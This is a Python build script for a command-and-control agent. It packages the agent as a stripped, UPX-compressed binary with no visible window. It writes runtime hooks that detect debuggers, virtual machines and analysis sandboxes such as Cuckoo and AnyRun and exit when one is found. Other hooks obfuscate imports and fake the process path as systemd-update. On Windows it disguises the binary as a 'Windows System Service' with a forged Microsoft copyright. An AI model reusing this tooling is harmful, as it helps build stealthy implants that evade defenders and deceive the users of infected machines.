#!/usr/bin/env python3
"""
C2 Agent Build Hardened - PyInstaller + UPX + Anti-Analysis
Generates standalone, obfuscated, anti-debug/anti-VM agent binary.
"""
import argparse
import hashlib
import os
import platform
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path
from typing import Any, Dict


def check_dependencies(require_upx: bool = True) -> bool:
    """Verify required tools are installed."""
    tools = {
        "pyinstaller": "pip install pyinstaller",
        "python3": "system python3",
    }
    if require_upx:
        tools["upx"] = "apt install upx (or brew install upx)"
    missing = []
    for tool, install_hint in tools.items():
        if shutil.which(tool) is None:
            missing.append(f"  {tool}: {install_hint}")
    if missing:
        print("❌ Missing dependencies:")
        for m in missing:
            print(m)
        return False
    return True


def get_version() -> str:
    """Get version from git or timestamp."""
    try:
        version = subprocess.check_output(
            ["git", "describe", "--tags", "--always", "--dirty"],
            stderr=subprocess.DEVNULL, text=True
        ).strip()
        return version
    except Exception:
        from datetime import datetime, timezone
        return datetime.now(timezone.utc).strftime("%Y%m%d-%H%M%S")


def build_agent(
    project_dir: Path,
    output_dir: Path,
    onefile: bool = True,
    console: bool = False,
    upx: bool = True,
    strip: bool = True,
    anti_debug: bool = True,
    anti_vm: bool = True,
    obfuscate: bool = True,
    custom_name: str = None,
) -> Dict[str, Any]:
    """Build hardened agent binary."""

    version = get_version()
    agent_name = custom_name or f"c2-agent-{version}"
    if platform.system().lower() == "windows":
        agent_name += ".exe"

    # Prepare build directory
    build_dir = project_dir / "build_agent"
    dist_dir = project_dir / "dist_agent"
    build_dir.mkdir(exist_ok=True)
    dist_dir.mkdir(exist_ok=True)

    # Generate spec file content
    spec_content = generate_spec(
        project_dir=project_dir,
        agent_name=agent_name,
        onefile=onefile,
        console=console,
        upx=upx,
        strip=strip,
        anti_debug=anti_debug,
        anti_vm=anti_vm,
        obfuscate=obfuscate,
    )

    spec_path = build_dir / f"{agent_name}.spec"
    spec_path.write_text(spec_content)

    # Run PyInstaller
    print(f"[+] Building {agent_name} (version: {version})")
    cmd = [
        sys.executable, "-m", "PyInstaller",
        "--clean",
        "--noconfirm",
        str(spec_path),
    ]
    if upx and shutil.which("upx"):
        cmd.append("--upx-dir=" + str(Path(shutil.which("upx")).parent))

    result = subprocess.run(cmd, cwd=str(project_dir), capture_output=True, text=True)
    if result.returncode != 0:
        return {"success": False, "error": f"PyInstaller failed:\n{result.stderr}"}

    # Locate output
    output_binary = dist_dir / agent_name
    if not output_binary.exists():
        # Try default dist location
        default_dist = project_dir / "dist" / agent_name
        if default_dist.exists():
            output_binary = default_dist

    if not output_binary.exists():
        return {"success": False, "error": f"Output binary not found in {dist_dir}"}

    # Copy to final output dir
    final_binary = output_dir / agent_name
    shutil.copy2(output_binary, final_binary)
    os.chmod(final_binary, 0o755)

    # Calculate hash
    sha256_hash = hashlib.sha256(final_binary.read_bytes()).hexdigest()
    size_mb = final_binary.stat().st_size / (1024 * 1024)

    # Cleanup
    shutil.rmtree(build_dir, ignore_errors=True)
    shutil.rmtree(dist_dir, ignore_errors=True)
    shutil.rmtree(project_dir / "__pycache__", ignore_errors=True)
    for spec in project_dir.glob("*.spec"):
        spec.unlink(missing_ok=True)

    return {
        "success": True,
        "binary": str(final_binary),
        "version": version,
        "sha256": sha256_hash,
        "size_mb": round(size_mb, 2),
        "features": {
            "onefile": onefile,
            "console": console,
            "upx": upx,
            "strip": strip,
            "anti_debug": anti_debug,
            "anti_vm": anti_vm,
            "obfuscate": obfuscate,
        }
    }


def generate_spec(
    project_dir: Path,
    agent_name: str,
    onefile: bool,
    console: bool,
    upx: bool,
    strip: bool,
    anti_debug: bool,
    anti_vm: bool,
    obfuscate: bool,
) -> str:
    """Generate PyInstaller .spec file with hardened settings."""

    # Runtime hooks for anti-analysis
    runtime_hooks = []
    if anti_debug:
        runtime_hooks.append("agent/runtime_hooks/anti_debug.py")
    if anti_vm:
        runtime_hooks.append("agent/runtime_hooks/anti_vm.py")
    if obfuscate:
        runtime_hooks.append("agent/runtime_hooks/obfuscate_imports.py")

    # Hidden imports for the minimal runtime. Agent feature modules are
    # intentionally not bundled; they are delivered through the signed
    # catalog after the loader verifies them.
    hidden_imports = [
        "agent.core.transport",
        "agent.core.crypto",
        "agent.core.beacon",
        "agent.core.fronting",
        "agent.core.module_loader",
        "cryptography",
        "aiohttp",
        "aiohttp.web",
        "aiohttp.client",
        "asyncio",
        "json",
        "base64",
        "hashlib",
        "os",
        "sys",
        "platform",
        "subprocess",
        "tempfile",
        "pathlib",
        "shutil",
        "signal",
        "time",
        "datetime",
        "uuid",
    ]

    spec = f'''# -*- mode: python ; coding: utf-8 -*-
block_cipher = None

a = Analysis(
    ['{project_dir / "agent" / "main.py"}'],
    pathex=['{project_dir}'],
    binaries=[],
    datas=[
        ('{project_dir / "config.py"}', '.'),
    ],
    hiddenimports={hidden_imports},
    hookspath=[],
    hooksconfig={{}},
    runtime_hooks={runtime_hooks},
    excludes=[
        'tkinter', 'matplotlib', 'numpy', 'pandas', 'scipy',
        'PIL', 'cv2', 'torch', 'tensorflow', 'jupyter',
        'IPython', 'notebook', 'pytest', 'unittest', 'doctest',
        'pdb', 'pydoc', 'html', 'xmlrpc', 'ftplib',
        'imaplib', 'poplib', 'smtplib', 'nntplib', 'telnetlib',
    ],
    win_no_prefer_redirects=False,
    win_private_assemblies=False,
    cipher=block_cipher,
    noarchive=False,
)

pyz = PYZ(a.pure, a.zipped_data, cipher=block_cipher)

exe = EXE(
    pyz,
    a.scripts,
    a.binaries,
    a.zipfiles,
    a.datas,
    [],
    name='{agent_name}',
    debug=False,
    bootloader_ignore_signals=False,
    strip={strip},
    upx={upx},
    upx_exclude=[],
    runtime_tmpdir=None,
    console={console},
    disable_windowed_traceback=True,
    argv_emulation=False,
    target_arch=None,
    codesign_identity=None,
    entitlements_file=None,
)

'''

    if platform.system().lower() == "windows":
        spec += f'''
# Windows-specific: version info, manifest
from PyInstaller.utils.win32 import versioninfo
version_info = versioninfo.VSVersionInfo(
    ffi=versioninfo.FixedFileInfo(
        filevers=(1, 0, 0, 0),
        prodvers=(1, 0, 0, 0),
        mask=0x3f,
        flags=0,
        OS=0x40004,
        fileType=0x1,
        subtype=0,
        date=(0, 0)
    ),
    kids=[
        versioninfo.StringFileInfo([
            versioninfo.StringTable(
                '040904B0',  # English US
                [
                    versioninfo.StringStruct('CompanyName', 'C2 Framework'),
                    versioninfo.StringStruct('FileDescription', 'System Update Service'),
                    versioninfo.StringStruct('FileVersion', '1.0.0.0'),
                    versioninfo.StringStruct('InternalName', '{agent_name}'),
                    versioninfo.StringStruct('LegalCopyright', '© 2024 Microsoft Corporation'),
                    versioninfo.StringStruct('OriginalFilename', '{agent_name}'),
                    versioninfo.StringStruct('ProductName', 'Windows System Service'),
                    versioninfo.StringStruct('ProductVersion', '1.0.0.0'),
                ]
            )
        ]),
        versioninfo.VarFileInfo([
            versioninfo.VarStruct('Translation', [1033, 1200])
        ])
    ]
)

exe.version = version_info
'''
        if not console:
            spec += "exe.manifest = '''<?xml version='1.0' encoding='UTF-8' standalone='yes'?>\\n<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>\\n  <trustInfo xmlns='urn:schemas-microsoft-com:asm.v2'>\\n    <security>\\n      <requestedPrivileges>\\n        <requestedExecutionLevel level='asInvoker' uiAccess='false'/>\\n      </requestedPrivileges>\\n    </security>\\n  </trustInfo>\\n  <compatibility xmlns='urn:schemas-microsoft-com:compatibility.v1'>\\n    <application>\\n      <supportedOS Id='{{e2011457-1546-43c5-a5fe-008deee3d3f0}}'/>\\n      <supportedOS Id='{{35138b9a-5d96-4fbd-8e2d-a2440225f93a}}'/>\\n      <supportedOS Id='{{4a2f28e3-53b9-4441-bb9a-983e1f3c9e8e}}'/>\\n      <supportedOS Id='{{1f676c76-80e1-4239-95bb-83d0f6d0da78}}'/>\\n      <supportedOS Id='{{8e0f7a12-bfb3-4fe8-b9a5-48fd50a15a9a}}'/>\\n    </application>\\n  </compatibility>\\n</assembly>\\n'''\n"

    return spec


def create_runtime_hooks(project_dir: Path) -> None:
    """Create runtime hook scripts for anti-analysis."""
    hooks_dir = project_dir / "agent" / "runtime_hooks"
    hooks_dir.mkdir(parents=True, exist_ok=True)

    # anti_debug.py
    (hooks_dir / "anti_debug.py").write_text('''
import sys
import os
import ctypes
import platform

def _anti_debug():
    """Detect and exit if debugger attached."""
    if platform.system().lower() == "windows":
        # Check if being debugged (IsDebuggerPresent)
        kernel32 = ctypes.windll.kernel32
        if kernel32.IsDebuggerPresent():
            os._exit(1)
        # Check remote debugger (CheckRemoteDebuggerPresent)
        pid = kernel32.GetCurrentProcess()
        debugged = ctypes.c_bool()
        if kernel32.CheckRemoteDebuggerPresent(pid, ctypes.byref(debugged)):
            if debugged.value:
                os._exit(1)
        # NtGlobalFlag (PEB offset 0x68/0xBC)
        try:
            ntdll = ctypes.windll.ntdll
            peb = ctypes.c_void_p()
            ntdll.NtQueryInformationProcess(
                kernel32.GetCurrentProcess(), 0, ctypes.byref(peb), ctypes.sizeof(peb), None
            )
            # PEB->NtGlobalFlag at offset 0x68 (x86) or 0xBC (x64)
            offset = 0xBC if sys.maxsize > 2**32 else 0x68
            flag_addr = ctypes.c_ulong.from_address(peb.value + offset)
            if flag_addr.value & 0x70:  # FLG_HEAP_ENABLE_TAIL_CHECK | FLG_HEAP_ENABLE_FREE_CHECK | FLG_HEAP_VALIDATE_PARAMETERS
                os._exit(1)
        except Exception:
            pass
    else:
        # Linux: ptrace(PTRACE_TRACEME) - fails if already traced
        try:
            libc = ctypes.CDLL("libc.so.6")
            if libc.ptrace(0, 0, 0, 0) == -1:  # PTRACE_TRACEME = 0
                os._exit(1)
            # Check /proc/self/status for TracerPid
            with open("/proc/self/status", "r") as f:
                for line in f:
                    if line.startswith("TracerPid:") and int(line.split()[1]) != 0:
                        os._exit(1)
        except Exception:
            pass

    # Timing check (RDTSC delta)
    import time
    t1 = time.perf_counter_ns()
    _ = sum(range(1000))
    t2 = time.perf_counter_ns()
    if (t2 - t1) > 50_000_000:  # >50ms for trivial loop = debugger single-step
        os._exit(1)

_anti_debug()
''')

    # anti_vm.py
    (hooks_dir / "anti_vm.py").write_text('''
import os
import sys
import platform
import subprocess
import re

def _anti_vm():
    """Detect VM/Sandbox and exit."""
    system = platform.system().lower()
    indicators = []

    if system == "windows":
        # Registry checks
        vm_reg_keys = [
            r"SYSTEM\\CurrentControlSet\\Services\\Disk\\Enum",  # VMware/VirtualBox/QEMU
            r"SYSTEM\\CurrentControlSet\\Control\\Class\\{{4D36E968-E325-11CE-BFC1-08002BE10318}}",  # Video
        ]
        try:
            import winreg
            for key_path in vm_reg_keys:
                try:
                    with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key_path) as k:
                        i = 0
                        while True:
                            val = winreg.EnumValue(k, i)
                            if any(v in str(val).lower() for v in ["vmware", "virtualbox", "vbox", "qemu", "parallels", "xen", "hyper-v"]):
                                indicators.append(f"Registry: {key_path} -> {val}")
                            i += 1
                except Exception:
                    pass
        except Exception:
            pass

        # WMI queries
        try:
            wmi_checks = [
                ("Win32_ComputerSystem", "Manufacturer", ["vmware", "innotek", "qemu", "parallels", "xen", "microsoft corporation"]),
                ("Win32_BIOS", "Manufacturer", ["vmware", "innotek", "qemu", "parallels", "xen"]),
                ("Win32_BaseBoard", "Product", ["virtualbox", "vmware", "xen"]),
            ]
            for wmi_class, prop, keywords in wmi_checks:
                out = subprocess.check_output(["wmic", wmi_class, "get", prop], stderr=subprocess.DEVNULL, text=True)
                for kw in keywords:
                    if kw in out.lower():
                        indicators.append(f"WMI: {wmi_class}.{prop} -> {kw}")
        except Exception:
            pass

        # MAC address prefixes
        try:
            import uuid
            mac = uuid.getnode()
            mac_str = f"{mac:012x}"
            vm_ouis = ["00:05:69", "00:0c:29", "00:1c:14", "00:50:56", "08:00:27", "0a:00:27", "00:16:3e", "00:1c:42"]
            if any(mac_str.startswith(oui.replace(":", "")) for oui in vm_ouis):
                indicators.append(f"MAC OUI: {mac_str[:6]}")
        except Exception:
            pass

    else:
        # Linux: DMI/SMBIOS
        dmi_paths = [
            "/sys/class/dmi/id/product_name",
            "/sys/class/dmi/id/sys_vendor",
            "/sys/class/dmi/id/board_vendor",
            "/sys/class/dmi/id/bios_vendor",
        ]
        vm_keywords = ["vmware", "virtualbox", "vbox", "qemu", "parallels", "xen", "kvm", "microsoft corporation", "innotek", "bochs"]
        for path in dmi_paths:
            try:
                with open(path, "r") as f:
                    content = f.read().lower()
                    for kw in vm_keywords:
                        if kw in content:
                            indicators.append(f"DMI: {path} -> {kw}")
            except Exception:
                pass

        # /proc/cpuinfo hypervisor flag
        try:
            with open("/proc/cpuinfo", "r") as f:
                if "hypervisor" in f.read().lower():
                    indicators.append("/proc/cpuinfo: hypervisor flag")
        except Exception:
            pass

        # Loaded kernel modules
        try:
            with open("/proc/modules", "r") as f:
                mods = f.read().lower()
                for vm_mod in ["vmw_vmci", "vmhgfs", "vboxguest", "vboxsf", "xen", "kvm", "hv_vmbus", "hv_netvsc"]:
                    if vm_mod in mods:
                        indicators.append(f"Kernel module: {vm_mod}")
        except Exception:
            pass

    # Common: suspicious environment
    suspicious_env = ["VBOX_", "VMWARE_", "QEMU_", "XEN_", "SANDBOX", "CUCKOO", "ANYRUN", "HYBRID_ANALYSIS"]
    for env_var in suspicious_env:
        if env_var in os.environ:
            indicators.append(f"Env var: {env_var}")

    if indicators:
        print(f"[Anti-VM] Detected: {', '.join(indicators)}", file=sys.stderr)
        os._exit(1)

_anti_vm()
''')

    # obfuscate_imports.py
    (hooks_dir / "obfuscate_imports.py").write_text('''
import sys
import importlib
import types

# Rename common suspicious modules in sys.modules
_rename_map = {
    "cryptography": "_crypto",
    "aiohttp": "_http",
    "asyncio": "_async",
    "subprocess": "_subp",
    "ctypes": "_ct",
    "platform": "_plt",
    "socket": "_sock",
    "ssl": "_ssl",
    "tempfile": "_tmp",
    "pathlib": "_path",
    "shutil": "_sh",
    "base64": "_b64",
    "hashlib": "_hash",
    "json": "_json",
    "uuid": "_uid",
}

for orig, new in _rename_map.items():
    if orig in sys.modules:
        sys.modules[new] = sys.modules[orig]
        # Don't delete original to avoid breaking code that imports directly

# Remove sensitive entries from sys.path
_sys_paths = [p for p in sys.path if not any(x in p.lower() for x in ["site-packages", "dist-packages", "site-packages"])]
sys.path = _sys_paths

# Fake __file__ for main module
if "__main__" in sys.modules:
    sys.modules["__main__"].__file__ = "/usr/bin/systemd-update"
''')

    print(f"[+] Created runtime hooks in {hooks_dir}")


def main():
    parser = argparse.ArgumentParser(description="C2 Agent Build Hardened")
    parser.add_argument("--project-dir", default=".", help="Project root directory")
    parser.add_argument("--output-dir", default="./dist", help="Output directory for binary")
    parser.add_argument("--name", help="Custom binary name (default: c2-agent-<version>)")
    parser.add_argument("--onefile", action="store_true", default=True, help="Single file executable")
    parser.add_argument("--no-onefile", action="store_false", dest="onefile", help="Directory mode")
    parser.add_argument("--console", action="store_true", help="Show console (debug)")
    parser.add_argument("--no-console", action="store_false", dest="console", help="Hide console (default)")
    parser.add_argument("--upx", action="store_true", default=True, help="Compress with UPX")
    parser.add_argument("--no-upx", action="store_false", dest="upx", help="Disable UPX")
    parser.add_argument("--strip", action="store_true", default=True, help="Strip symbols")
    parser.add_argument("--no-strip", action="store_false", dest="strip", help="Keep symbols")
    parser.add_argument("--anti-debug", action="store_true", default=True, help="Enable anti-debug")
    parser.add_argument("--no-anti-debug", action="store_false", dest="anti_debug", help="Disable anti-debug")
    parser.add_argument("--anti-vm", action="store_true", default=True, help="Enable anti-VM")
    parser.add_argument("--no-anti-vm", action="store_false", dest="anti_vm", help="Disable anti-VM")
    parser.add_argument("--obfuscate", action="store_true", default=True, help="Obfuscate imports")
    parser.add_argument("--no-obfuscate", action="store_false", dest="obfuscate", help="Disable obfuscation")
    parser.add_argument("--check-deps", action="store_true", help="Only check dependencies")

    args = parser.parse_args()

    if args.check_deps:
        if check_dependencies():
            print("✅ All dependencies available")
            return 0
        return 1

    project_dir = Path(args.project_dir).resolve()
    output_dir = Path(args.output_dir).resolve()

    if not check_dependencies(require_upx=args.upx):
        return 1

    # Create runtime hooks
    create_runtime_hooks(project_dir)

    # Build
    result = build_agent(
        project_dir=project_dir,
        output_dir=output_dir,
        onefile=args.onefile,
        console=args.console,
        upx=args.upx,
        strip=args.strip,
        anti_debug=args.anti_debug,
        anti_vm=args.anti_vm,
        obfuscate=args.obfuscate,
        custom_name=args.name,
    )

    if result["success"]:
        print(f"\n✅ Build successful!")
        print(f"   Binary: {result['binary']}")
        print(f"   Version: {result['version']}")
        print(f"   SHA256: {result['sha256']}")
        print(f"   Size: {result['size_mb']} MB")
        print(f"   Features: {result['features']}")
        return 0
    else:
        print(f"\n❌ Build failed: {result['error']}")
        return 1


if __name__ == "__main__":
    import platform
    sys.exit(main())
